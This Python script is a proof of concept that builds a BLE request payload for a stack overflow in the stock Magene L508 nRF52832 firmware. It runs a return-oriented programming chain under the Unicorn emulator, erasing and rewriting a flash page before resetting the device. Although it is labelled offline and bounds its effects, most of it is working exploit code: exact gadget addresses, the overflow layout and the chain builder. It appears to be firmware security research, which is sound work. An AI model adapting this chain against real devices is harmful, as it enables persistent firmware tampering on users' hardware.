#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Offline ROP flash-write chain proof for the stock Magene L508 nRF52832 app.

STRICTLY OFFLINE. Uses real stock app 0.116 bytes at base 0x26000 in Unicorn
2.1.4, the real Q 0x22 priming + Q 0x26 overflow entry, and real application
gadgets. No BLE, hardware, or live device is accessed.

What is DIRECTLY EMULATED (real app bytes from the stock BIN)
------------------------------------------------------------
* Q 0x22 node-1 priming -> response[5..12] = saved r4 / saved LR
  (r4=0x20006813, LR=0x000294df) via real handlers/builders.
* Q 0x26 chunk_len=256 overflow -> FUN_0002ff48 saved r4/LR overwrite.
* Stage-1 gadget 0x294DE -> descriptor -> real FUN_0002e30c -> real
  block_copy (0x26464) into the caller stack.
* Chain start at caller SP via 0x2EFCE pop {r0,r1,r2,r3,r4,pc}.
* Real block_copy call 0x26464: copies page 0x2F000 (4096 bytes) from the
  stock flash image into scratch RAM 0x2000A000..0x2000AFFF.
* Optional real store gadget 0x346CE: writes the 2-byte revision patch
  0x2375 (movs r3,#0x75) to scratch+0x08C.
* Real app SDH disable request wrapper 0x313AC -> real observers/cleanup ->
  svc 0x11 instruction site 0x313D2.
* Real app FDS flash SVC sites 0x32E6E (svc 0x28 erase) and 0x32E64
  (svc 0x29 write) with their real post-SVC success epilogue (0x32E3C pop).
* Real app reset code 0x2C816 (AIRCR.SYSRESETREQ), reached directly as the
  PC popped from the write-SVC success frame (no extra chain words).

What is MODELED (explicitly labelled; NOT executed real S313)
-------------------------------------------------------------
* SoftDevice SVC instructions are intercepted at their app flash sites.
  - svc 0x11 (SD_SOFTDEVICE_DISABLE): modeled success, sets sd_disabled.
  - svc 0x28/0x29 (SD_FLASH_PAGE_ERASE / SD_FLASH_WRITE): modeled as
    SYNCHRONOUS operations because sd_softdevice_disable was performed
    first (nrf_soc.h: "If the SoftDevice is not enabled no event will be
    generated, and this call will return NRF_SUCCESS when the write/erase
    has been completed"). Each hook validates arguments, applies the real
    NVMC erase/write semantics (erase -> 0xFF; word write = AND) to a
    separate 512 KiB shadow flash model, and returns r0=0.
  - If any flash SVC occurs while sd_disabled is False, the harness fails.
* Real runtime RAM state: app SDH state byte [0x20003734]=1 is pre-set
  (normally set when the app enabled the SoftDevice). FDS state is idle
  (zero), matching normal runtime outside FDS operations.
* SCS/NVIC page 0xE000E000 is mapped writable so the real app critical-
  section/observer code and reset code can execute their register stores.
* The shadow flash model is separate from Unicorn's executable flash, so the
  real app code remains intact while target-flash effects are verified.

Stack-address independence: the payload contains no absolute stack address;
the same full chain is verified at stack tops 0x20009600 and 0x20007900, and
with 0xAA bytes beyond the actual BLE wire length.

On SD-enabled async semantics (documented, not used by this chain):
  With SD enabled, sd_flash_write/sd_flash_page_erase return after accepting
  the command and completion is signalled by exactly one SoftDevice event
  (NRF_EVT_FLASH_OPERATION_SUCCESS=2 / NRF_EVT_FLASH_OPERATION_ERROR=3) read
  with sd_evt_get (SVC 0x4B). The chain deliberately disables the SoftDevice
  first so the SVC calls block until completion and reset cannot race an
  in-flight flash operation. Unverified hardware/SDK items are listed in
  docs/nrf52-security-and-dfu/NRF_FLASH_WRITE_PREP.md.

Usage:
    .venv-emu/bin/python tools/poc_nrf_flash_chain.py
    .venv-emu/bin/python tools/poc_nrf_flash_chain.py --variant identical
    .venv-emu/bin/python tools/poc_nrf_flash_chain.py --variant testapp
"""
from __future__ import annotations

import argparse
import os
import struct
import sys
import zlib

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from unicorn import UC_HOOK_MEM_WRITE, UC_PROT_ALL
from unicorn.arm_const import (
    UC_ARM_REG_PC, UC_ARM_REG_SP, UC_ARM_REG_R0, UC_ARM_REG_R1,
    UC_ARM_REG_R2, UC_ARM_REG_R4,
)

import poc_nrf_rop as rop

BASE = rop.BASE
APP_BIN = rop.APP_BIN
DATA_AREA = rop.DATA_AREA          # 0x20006804
RESP_BUF = rop.RESP_BUF
NODE_INFO = rop.NODE_INFO
REQ_BUF = rop.REQ_BUF

# --- fixed addresses / gadgets (all verified against stock BIN bytes) ---
F_STACKCOPY = rop.F_STACKCOPY       # 0x0002e30c
BLOCK_COPY = rop.BLOCK_COPY         # 0x00026464
G_DISPATCH = rop.G_DISPATCH         # 0x000294de
G_POP = 0x0002EFCE                  # pop {r0,r1,r2,r3,r4,pc}
G_CALL_STUB_R3 = 0x000328A0         # pop {r4,r5,lr}; bx r3  (3 stack words)
G_CALL_STUB_R2 = 0x0002B184         # pop {r4,lr}; bx r2     (2 stack words)
G_STORE16 = 0x000346CE              # strb r0,[r1]; lsrs r0,#8; strb r0,[r1,#1]; bx lr
G_STORE32 = 0x000284F6              # str r0,[r1]; bx lr
F_SDH_DISABLE = 0x000313AC          # app SDH disable request wrapper -> svc 0x11
SVC_DISABLE = 0x000313D2            # svc 0x11 site inside wrapper
SVC_FLASH_ERASE = 0x00032E6E        # svc 0x28 site
SVC_FLASH_WRITE = 0x00032E64        # svc 0x29 site
F_FDS_EPILOGUE = 0x00032E3C         # pop {r4,r5,r6,r7,r8,pc}
RESET_CODE = 0x0002C816             # dsb; AIRCR=0x05FA0004; dsb; wait loop
RESET_AFTER_STORE = 0x0002C82C
AIRCR_ADDR = 0xE000ED0C
AIRCR_EXPECT = 0x05FA0004

# --- chain/layout parameters ---
# Choose DATA_AREA[0x20..0x23] as FUN_0002e30c saved LR (0x0002efcf) and
# DATA_AREA[0x24..] as the chain; source base B is derived so the stage-2
# block_copy delivers that byte layout to the real caller stack S.
K_LR = 0x20
CHAIN_OFF = 0x24
STAGE2_SRC = DATA_AREA + K_LR - 0x109   # 0x2000671b
# DATA_AREA[0x04..0x09] = descriptor target/len table [d]:
#   [d]   = FUN_0002e30c | 1
#   [d+4] = stage-2 copy length (u16)
TABLE_OFF = 0x04
TABLE_PTR = DATA_AREA + TABLE_OFF       # 0x20006808

SCRATCH = 0x2000A000                    # safe 4 KiB scratch: above initial MSP
SCRATCH_SIZE = 0x1000
TARGET_PAGE_NUM = 0x2F
TARGET_PAGE_ADDR = 0x2F000
FAKE_STATE_PTR = DATA_AREA              # [r4+0x10] = DATA_AREA[0x10] = 1

PATCH_FILE_OFF = 0x2F08C - BASE         # revision immediate byte offset
PATCH_PAGE_OFF = 0x08C
PATCH_VALUE16 = 0x2375                  # bytes 75 23 -> movs r3,#0x75 ("0.117")

# live BLE write budget at ATT MTU 251 is 248 bytes; chain payloads stay well
# under that. Wire length is the last request byte actually consumed.
MAX_WIRE = 248

FULL_RAM_END = 0x20010000
SCS_BASE = 0xE000E000
FLASH_SIZE = 0x80000
FORBIDDEN_RANGES = [
    (0x00000000, 0x00026000, "MBR/SoftDevice/S313 region"),
    (0x00036000, 0x00080000, "beyond-app / bootloader / MBR params / settings"),
    (0x10001000, 0x10002000, "UICR"),
]


def build_q26_request(nwords: int, patch: bool) -> bytes:
    """Build the full 0xfe request buffer image for the Q26 overflow chain.

    The wire length actually needed is returned via wire_length(); bytes
    beyond it are unused by the chain and are overwritten by the harness with
    a dirty tail to mimic a short BLE write.
    """
    req = bytearray(0xFE)
    # Q 0x26 header (same as the proven Q26 entry):
    req[0] = 0x51
    req[1] = 0x26
    req[2] = (11 + 256) & 0xFF
    req[3] = ((11 + 256) >> 8) & 0xFF
    req[4] = 0x01                 # node 1
    req[5] = 0x33                 # passes FUN_00030430
    req[6] = 0x00
    req[7] = 0x00
    req[8] = 0x01                 # pkt_idx = 0x0100
    req[9] = 0x00
    req[10] = 0x01                # chunk_len = 256

    def data(off: int, blob: bytes) -> None:
        # DATA_AREA[k] == request[11+k] for k <= 242
        start = 11 + off
        req[start:start + len(blob)] = blob

    # Build chain words first so stage2 length can cover exactly the chain.
    words: list[int] = []

    def w(*vals: int) -> None:
        words.extend(v & 0xFFFFFFFF for v in vals)

    def emit_pop(r0=0, r1=0, r2=0, r3=0, r4=0, pc=0) -> None:
        w(r0, r1, r2, r3, r4, pc | 1)

    def emit_call_r3(target: int, r0=0, r1=0, r2=0) -> None:
        # pop gadget sets args and r3=target; 0x328a0 pops r4,r5,lr then bx r3
        w(r0, r1, r2, target | 1, 0, G_CALL_STUB_R3 | 1)
        w(0, 0, G_POP | 1)        # r4_new, r5_new, lr = continuation

    def emit_call_r2(target: int) -> None:
        w(0, 0, target | 1, 0, 0, G_CALL_STUB_R2 | 1)
        w(0, G_POP | 1)           # r4_new, lr = continuation

    def emit_svc(site: int, r0: int, r1: int, r2: int,
                 frame_pc: int) -> None:
        # pop gadget sets r0,r1,r2,r4=FAKE_STATE, pc=svc site
        w(r0, r1, r2, 0, FAKE_STATE_PTR, site | 1)
        # real success path at 0x32E8A -> 0x32E3C pop {r4..r8,pc}
        w(0, 0, 0, 0, 0, frame_pc | 1)

    # 1) block_copy(SCRATCH, TARGET_PAGE_ADDR, 0x1000)
    emit_call_r3(BLOCK_COPY, SCRATCH, TARGET_PAGE_ADDR, SCRATCH_SIZE)

    if patch:
        # 2) write 16-bit value 0x2375 at SCRATCH+0x8C using real store gadget
        #    (requires LR still == G_POP|1 from the previous call's LR value;
        #    0x346CE ends with bx lr).
        w(PATCH_VALUE16, SCRATCH + PATCH_PAGE_OFF, 0, 0, 0, G_STORE16 | 1)

    # 3) disable SoftDevice through the app's own SDH disable request wrapper
    #    (internally executes svc 0x11; modeled at the SVC boundary).
    emit_call_r2(F_SDH_DISABLE)

    # 4) sd_flash_page_erase(page 0x2F) -- synchronous because SD disabled
    emit_svc(SVC_FLASH_ERASE, TARGET_PAGE_NUM, 0, 0, G_POP | 1)

    # 5) sd_flash_write(0x2F000, SCRATCH, 1024 words) -- synchronous; reset is
    #    taken directly from its success frame's popped PC.
    emit_svc(SVC_FLASH_WRITE, TARGET_PAGE_ADDR, SCRATCH, SCRATCH_SIZE // 4,
             RESET_CODE | 1)

    if len(words) != nwords:
        raise AssertionError((len(words), nwords))
    chain_bytes = struct.pack("<%dI" % len(words), *words)
    if CHAIN_OFF + len(chain_bytes) > 243:
        raise AssertionError("chain overflows request-controlled DATA_AREA")
    data(CHAIN_OFF, chain_bytes)

    # Stage-2 copy length: cover DATA_AREA[K_LR .. last chain byte].
    last_data_off = CHAIN_OFF + len(chain_bytes) - 1
    stage2_len = last_data_off + (DATA_AREA - STAGE2_SRC) + 1
    assert stage2_len <= 0xFFFF

    # Descriptor table [d] + length; descriptor fields at r4=DATA_AREA+0x0f.
    data(TABLE_OFF, struct.pack("<I", F_STACKCOPY | 1))
    data(TABLE_OFF + 4, struct.pack("<H", stage2_len))
    data(0x0F, bytes([0]))                   # a = 0
    data(0x10, bytes([1]))                   # nonzero for SVC success check
    data(0x11, struct.pack("<H", 0))         # b unused (a=0)
    data(0x17, struct.pack("<I", TABLE_PTR)) # d
    data(0x1B, struct.pack("<I", STAGE2_SRC))  # c
    # saved r4 at DATA_AREA[0x1C..0x1F] overlaps the c pointer; unused.
    data(0x20, struct.pack("<I", G_POP | 1))  # stage-2 saved LR
    return bytes(req), stage2_len, last_data_off


def wire_length(last_data_off: int) -> int:
    # request index of last used DATA_AREA byte + 1
    return 11 + last_data_off + 1


class FlashShadow:
    """Modeled 512 KiB nRF52832 flash with NVMC semantics + bounds assertions."""

    def __init__(self, stock: bytes):
        self.mem = bytearray([0xFF]) * FLASH_SIZE
        self.mem[BASE:BASE + len(stock)] = stock
        self.ops: list[dict] = []
        self.touched_pages: set[int] = set()
        self.touched_ranges: list[tuple[int, int, str]] = []

    def _check_addr_range(self, lo: int, hi: int, what: str) -> None:
        for a, b, label in FORBIDDEN_RANGES:
            if lo < b and hi > a:
                raise AssertionError(f"{what} touches forbidden {label}: "
                                     f"0x{lo:x}..0x{hi:x}")
        if not (TARGET_PAGE_ADDR <= lo and hi <= TARGET_PAGE_ADDR + SCRATCH_SIZE):
            raise AssertionError(f"{what} outside target page 0x2F: "
                                 f"0x{lo:x}..0x{hi:x}")

    def erase_page(self, page: int) -> None:
        addr = page << 12
        self._check_addr_range(addr, addr + SCRATCH_SIZE, "erase")
        if page != TARGET_PAGE_NUM:
            raise AssertionError(f"unexpected erase page 0x{page:x}")
        self.mem[addr:addr + SCRATCH_SIZE] = b"\xFF" * SCRATCH_SIZE
        self.touched_pages.add(page)
        self.touched_ranges.append((addr, addr + SCRATCH_SIZE, "erase"))
        self.ops.append({"op": "erase", "page": page, "addr": addr})

    def write_words(self, dst: int, data: bytes, nwords: int) -> None:
        size = nwords * 4
        if dst % 4:
            raise AssertionError(f"unaligned flash write dst 0x{dst:x}")
        self._check_addr_range(dst, dst + size, "write")
        if size <= 0 or size > SCRATCH_SIZE:
            raise AssertionError(f"bad write word count {nwords}")
        for i in range(size):
            if (dst + i) >> 12 != TARGET_PAGE_NUM:
                raise AssertionError("write crosses page 0x2F boundary")
            # real NVMC write: bits can only clear (1 -> 0)
            self.mem[dst + i] &= data[i]
        self.touched_pages.add(dst >> 12)
        self.touched_ranges.append((dst, dst + size, "write"))
        self.ops.append({"op": "write", "dst": dst, "nwords": nwords,
                         "size": size})


class FlashChainRun:
    def __init__(self, variant: str, stack_top: int, dirty_tail: bool = True):
        self.variant = variant
        self.stack_top = stack_top
        self.dirty_tail = dirty_tail
        self.emu = rop.RopEmu()
        self.emu.reset_ram()
        self.emu.install_common_stubs()

        # Map Cortex-M SCS/NVIC page for real critical-section/reset stores.
        try:
            self.emu.uc.mem_map(SCS_BASE, 0x1000, UC_PROT_ALL)
        except Exception:
            pass
        self.emu.write(AIRCR_ADDR, struct.pack("<I", 0))
        # Modeled normal runtime state: SDH state byte != 0 so the app's own
        # 0x313AC wrapper proceeds to svc 0x11; FDS busy flag [0x2000613C]=0.
        self.emu.write(0x20003734, bytes([1, 0, 0, 0]))
        assert self.emu.mem(0x2000613C, 1) == b"\x00"

        with open(APP_BIN, "rb") as fh:
            self.stock = fh.read()
        self.flash = FlashShadow(self.stock)

        self.sd_disabled = False
        self.svc_calls: list[dict] = []
        self.writes: list[tuple[int, int, int]] = []
        self._install_svc_hooks()

        self.patch = (variant == "testapp")
        self.nwords = 47 if self.patch else 41
        self.req, self.stage2_len, self.last_data_off = build_q26_request(
            self.nwords, self.patch)
        self.wire_len = wire_length(self.last_data_off)
        assert self.wire_len <= MAX_WIRE, self.wire_len

    def _install_svc_hooks(self) -> None:
        uc = self.emu.uc

        def expect_svc(site: int, opcode: int) -> None:
            code = bytes(uc.mem_read(site, 2))
            want = struct.pack("<H", 0xDF00 | opcode)
            if code != want:
                raise AssertionError(
                    f"site 0x{site:x} has {code.hex()}, expected {want.hex()}")

        expect_svc(SVC_DISABLE, 0x11)
        expect_svc(SVC_FLASH_ERASE, 0x28)
        expect_svc(SVC_FLASH_WRITE, 0x29)

        def disable_hook(uc):
            self.svc_calls.append({
                "svc": 0x11, "site": SVC_DISABLE,
                "args": (uc.reg_read(UC_ARM_REG_R0), uc.reg_read(UC_ARM_REG_R1),
                         uc.reg_read(UC_ARM_REG_R2)),
            })
            self.sd_disabled = True
            uc.reg_write(UC_ARM_REG_R0, 0)
            uc.reg_write(UC_ARM_REG_PC, (SVC_DISABLE + 2) | 1)

        def erase_hook(uc):
            r0 = uc.reg_read(UC_ARM_REG_R0)
            r1 = uc.reg_read(UC_ARM_REG_R1)
            r2 = uc.reg_read(UC_ARM_REG_R2)
            if not self.sd_disabled:
                raise AssertionError("sd_flash_page_erase while SD enabled")
            if r0 != TARGET_PAGE_NUM:
                raise AssertionError(f"erase page arg 0x{r0:x} != 0x2f")
            self.flash.erase_page(r0)
            self.svc_calls.append({
                "svc": 0x28, "site": SVC_FLASH_ERASE, "args": (r0, r1, r2),
            })
            uc.reg_write(UC_ARM_REG_R0, 0)  # modeled synchronous NRF_SUCCESS
            uc.reg_write(UC_ARM_REG_PC, (SVC_FLASH_ERASE + 2) | 1)

        def write_hook(uc):
            r0 = uc.reg_read(UC_ARM_REG_R0)
            r1 = uc.reg_read(UC_ARM_REG_R1)
            r2 = uc.reg_read(UC_ARM_REG_R2)
            if not self.sd_disabled:
                raise AssertionError("sd_flash_write while SD enabled")
            if r0 != TARGET_PAGE_ADDR:
                raise AssertionError(f"write dst 0x{r0:x} != 0x2f000")
            if r1 != SCRATCH:
                raise AssertionError(f"write src 0x{r1:x} != 0x{SCRATCH:x}")
            if r2 != SCRATCH_SIZE // 4:
                raise AssertionError(f"write words {r2} != 1024")
            src = bytes(uc.mem_read(r1, r2 * 4))
            self.flash.write_words(r0, src, r2)
            self.svc_calls.append({
                "svc": 0x29, "site": SVC_FLASH_WRITE, "args": (r0, r1, r2),
                "src_first_word": struct.unpack_from("<I", src, 0)[0],
            })
            uc.reg_write(UC_ARM_REG_R0, 0)  # modeled synchronous NRF_SUCCESS
            uc.reg_write(UC_ARM_REG_PC, (SVC_FLASH_WRITE + 2) | 1)

        self.emu.stubs[SVC_DISABLE] = disable_hook
        self.emu.stubs[SVC_FLASH_ERASE] = erase_hook
        self.emu.stubs[SVC_FLASH_WRITE] = write_hook

    def _mem_write_guard(self, uc, access, address, size, value, user_data):
        self.writes.append((address, size, value))

    def run(self) -> dict:
        emu = self.emu
        stack = self.stack_top
        node = rop.make_node(G_DISPATCH)
        resp = rop.prime_q22_response(emu, stack, node)
        assert struct.unpack_from("<I", resp, 5)[0] == 0x20006813
        assert struct.unpack_from("<I", resp, 9)[0] == 0x000294DF

        # Simulate the actual BLE write length + arbitrary/stale tail bytes.
        if self.dirty_tail and self.wire_len < 0xFE:
            sim = self.req[:self.wire_len] + b"\xAA" * (0xFE - self.wire_len)
        else:
            sim = self.req
        data = rop.run_q26_request(emu, stack, sim)
        assert data[248:252] == resp[5:9]
        assert data[252:256] == resp[9:13]
        assert data[0x20:0x24] == struct.pack("<I", G_POP | 1)

        saved_r4, saved_lr = rop.run_frame_builder_to_gadget(emu, stack)
        assert saved_r4 == 0x20006813 and saved_lr == 0x000294DF
        assert struct.unpack("<H", emu.mem(TABLE_PTR + 4, 2))[
            0] == self.stage2_len

        uc = emu.uc
        uc.hook_add(UC_HOOK_MEM_WRITE, self._mem_write_guard)
        emu.trace.clear()
        end = emu.run(G_DISPATCH, RESET_AFTER_STORE, max_steps=800000)
        assert end == RESET_AFTER_STORE, (
            f"stopped at 0x{end:08x}, expected 0x{RESET_AFTER_STORE:08x}")

        # Reset sequence reached via real W 0x13 AIRCR store.
        aircr = struct.unpack("<I", emu.mem(AIRCR_ADDR, 4))[0]
        assert aircr == AIRCR_EXPECT, hex(aircr)
        assert emu.mem(RESET_AFTER_STORE, 4) == bytes.fromhex("00 bf fd e7")

        # No emulator flash writes: only RAM and SCS/NVIC/AIRCR writes.
        for addr, size, _val in self.writes:
            if 0x20000000 <= addr < FULL_RAM_END:
                continue
            if SCS_BASE <= addr < SCS_BASE + 0x1000:
                continue
            raise AssertionError(f"unexpected write at 0x{addr:08x} size={size}")

        # Verify trace hits all real code/gadget addresses.
        important = [
            G_DISPATCH, F_STACKCOPY, BLOCK_COPY, G_POP,
            G_CALL_STUB_R2, F_SDH_DISABLE, SVC_DISABLE,
            SVC_FLASH_ERASE, SVC_FLASH_WRITE, F_FDS_EPILOGUE, RESET_CODE,
        ]
        if self.patch:
            important.append(G_STORE16)
        for a in important:
            assert a in emu.trace, f"0x{a:08x} not in trace"

        # SVC call order / arguments / modeled semantics.
        assert [c["svc"] for c in self.svc_calls] == [0x11, 0x28, 0x29], (
            self.svc_calls)
        erase_call, write_call = self.svc_calls[1], self.svc_calls[2]
        assert erase_call["args"] == (0x2F, 0, 0), erase_call
        assert write_call["args"] == (0x2F000, SCRATCH, 1024), write_call
        assert write_call["src_first_word"] == struct.unpack_from(
            "<I", self.expected_page(), 0)[0]

        # Shadow flash checks: only page 0x2F touched, and final image equals
        # the expected candidate (identical page or patched candidate).
        assert self.flash.touched_pages == {0x2F}
        for lo, hi, what in self.flash.touched_ranges:
            assert TARGET_PAGE_ADDR <= lo <= hi <= TARGET_PAGE_ADDR + 0x1000, (
                what, hex(lo), hex(hi))
        assert [o["op"] for o in self.flash.ops] == ["erase", "write"]
        page_after = bytes(self.flash.mem[TARGET_PAGE_ADDR:
                                         TARGET_PAGE_ADDR + 0x1000])
        assert page_after == self.expected_page(), "flash page content mismatch"
        # Whole app image check (all pages unchanged except 0x2F as expected).
        app_after = bytes(self.flash.mem[BASE:BASE + len(self.stock)])
        assert app_after[:len(self.stock)] == self.expected_image()
        # Vector table / size untouched.
        assert app_after[:0x100] == self.stock[:0x100]
        assert len(self.stock) == 0xF6DC

        # Scratch RAM still holds the page that was written from.
        scratch_after = bytes(uc.mem_read(SCRATCH, SCRATCH_SIZE))
        assert scratch_after == self.expected_page()
        assert scratch_after == page_after
        # Page 0x2F is not executed after erase/write before reset; chain code
        # lives in other pages. Confirm no code bytes in page 0x2F were read as
        # instructions after erase? (trace has no 0x2Fxxx except data hook not
        # in trace; reset/chain addresses are outside 0x2F000..0x2FFFF.)

        # Payload stack independence: no absolute stack address embedded.
        assert struct.pack("<I", self.stack_top) not in self.req
        assert struct.pack("<I", 0x20007900) not in self.req
        assert struct.pack("<I", 0x20009600) not in self.req

        return {
            "variant": self.variant,
            "stack_top": stack,
            "wire_len": self.wire_len,
            "wire_sha256": __import__("hashlib").sha256(
                self.req[:self.wire_len]).hexdigest(),
            "stage2_len": self.stage2_len,
            "last_data_off": self.last_data_off,
            "svc_calls": list(self.svc_calls),
            "flash_ops": list(self.flash.ops),
            "touched_ranges": list(self.flash.touched_ranges),
            "trace_important": important,
            "aircr": aircr,
            "scratch_sha256": __import__("hashlib").sha256(
                scratch_after).hexdigest(),
            "candidate_crc32": zlib.crc32(app_after) & 0xFFFFFFFF,
            "stock_crc32": zlib.crc32(self.stock) & 0xFFFFFFFF,
            "page_sha256": __import__("hashlib").sha256(
                page_after).hexdigest(),
            "dirty_tail": self.dirty_tail,
        }

    def expected_page(self) -> bytes:
        off = TARGET_PAGE_ADDR - BASE
        page = bytearray(self.stock[off:off + 0x1000])
        if self.patch:
            page[PATCH_PAGE_OFF] = 0x75
        return bytes(page)

    def expected_image(self) -> bytes:
        img = bytearray(self.stock)
        if self.patch:
            img[PATCH_FILE_OFF] = 0x75
        return bytes(img)


def run_and_print(variant: str, stack_top: int, dirty_tail: bool) -> dict:
    run = FlashChainRun(variant, stack_top, dirty_tail=dirty_tail)
    res = run.run()
    print(f"[{variant}] stack_top=0x{stack_top:08x} dirty_tail={dirty_tail} "
          f"PASS")
    print(f"  wire_len={res['wire_len']} (<= {MAX_WIRE}), "
          f"wire_sha256={res['wire_sha256']}")
    print(f"  stage2_len=0x{res['stage2_len']:x}, "
          f"last DATA_AREA offset=0x{res['last_data_off']:x}")
    print("  SVC calls:")
    for c in res["svc_calls"]:
        extra = (f" src_first_word=0x{c['src_first_word']:08x}"
                 if "src_first_word" in c else "")
        print(f"    svc 0x{c['svc']:02x} @ 0x{c['site']:08x} "
              f"args=(0x{c['args'][0]:x}, 0x{c['args'][1]:x}, "
              f"0x{c['args'][2]:x}){extra}")
    print("  modeled flash ops:", res["flash_ops"])
    print("  touched flash ranges:", [
        f"{what} 0x{lo:06x}..0x{hi:06x}"
        for lo, hi, what in res["touched_ranges"]])
    print(f"  reset AIRCR=0x{res['aircr']:08x}")
    print(f"  target page sha256={res['page_sha256']}")
    print(f"  candidate app crc32=0x{res['candidate_crc32']:08x} "
          f"(stock 0x{res['stock_crc32']:08x})")
    return res


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", choices=("all", "identical", "testapp"),
                    default="all")
    args = ap.parse_args()

    print("poc_nrf_flash_chain.py - offline ROP flash-write chain proof "
          "(stock app 0.116)")
    print("app binary:", APP_BIN, "base=0x%x" % BASE)
    print("scratch RAM: 0x%08x..0x%08x (%d bytes, above initial MSP 0x20009688)"
          % (SCRATCH, SCRATCH + SCRATCH_SIZE - 1, SCRATCH_SIZE))
    print("target page: 0x%02x (0x%08x..0x%08x)"
          % (TARGET_PAGE_NUM, TARGET_PAGE_ADDR,
             TARGET_PAGE_ADDR + 0x1000 - 1))
    print("chain layout: DATA_AREA[0x%02x..] -> caller stack S; "
          "stage2 source B=0x%08x" % (CHAIN_OFF, STAGE2_SRC))
    print()

    variants = (["identical", "testapp"] if args.variant == "all"
                else [args.variant])
    results = []
    for variant in variants:
        print("=" * 78)
        print("VARIANT:", variant,
              "(patching scratch+0x%02x = 0x%04x)" % (PATCH_PAGE_OFF,
                                                       PATCH_VALUE16)
              if variant == "testapp" else "(rewrite identical page 0x2F)")
        print("=" * 78)
        r1 = run_and_print(variant, 0x20009600, dirty_tail=True)
        r2 = run_and_print(variant, 0x20007900, dirty_tail=True)
        # also wire tail zeros for completeness
        r3 = run_and_print(variant, 0x20009600, dirty_tail=False)
        for k in ("wire_len", "wire_sha256", "stage2_len", "last_data_off",
                  "aircr", "candidate_crc32", "page_sha256",
                  "scratch_sha256"):
            assert r1[k] == r2[k] == r3[k], (k, r1[k], r2[k], r3[k])
        assert [c["svc"] for c in r1["svc_calls"]] == [
            c["svc"] for c in r2["svc_calls"]] == [0x11, 0x28, 0x29]
        print(f"  stack independence PASS at 0x20009600 and 0x20007900; "
              f"dirty tail 0xAA/zeros identical")
        results.append(r1)
        print()

    if len(results) == 2:
        ident, test = results
        assert ident["candidate_crc32"] == ident["stock_crc32"]
        assert test["candidate_crc32"] != test["stock_crc32"]
        assert test["trace_important"].count(G_STORE16) == 1
        assert test["wire_len"] > ident["wire_len"] - 1
        print("=" * 78)
        print("SUMMARY")
        print(f"  identical-page rewrite: page 0x2F bytes unchanged, app CRC32 "
              f"0x{ident['candidate_crc32']:08x} == stock")
        print(f"  minimal test app: byte 0x2F08C 0x74->0x75 (DIS '0.116'->"
              f"'0.117'), CRC32 0x{test['candidate_crc32']:08x}")
        print("  Bootloader/SoftDevice/settings/UICR ranges untouched; only "
              "page 0x2F erased/written.")
        print("  SVC 0x28/0x29 modeled synchronous after modeled svc 0x11 "
              "disable; real S313 not executed.")
    print("=" * 78)
    print("ALL OFFLINE FLASH-CHAIN CHECKS PASSED")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
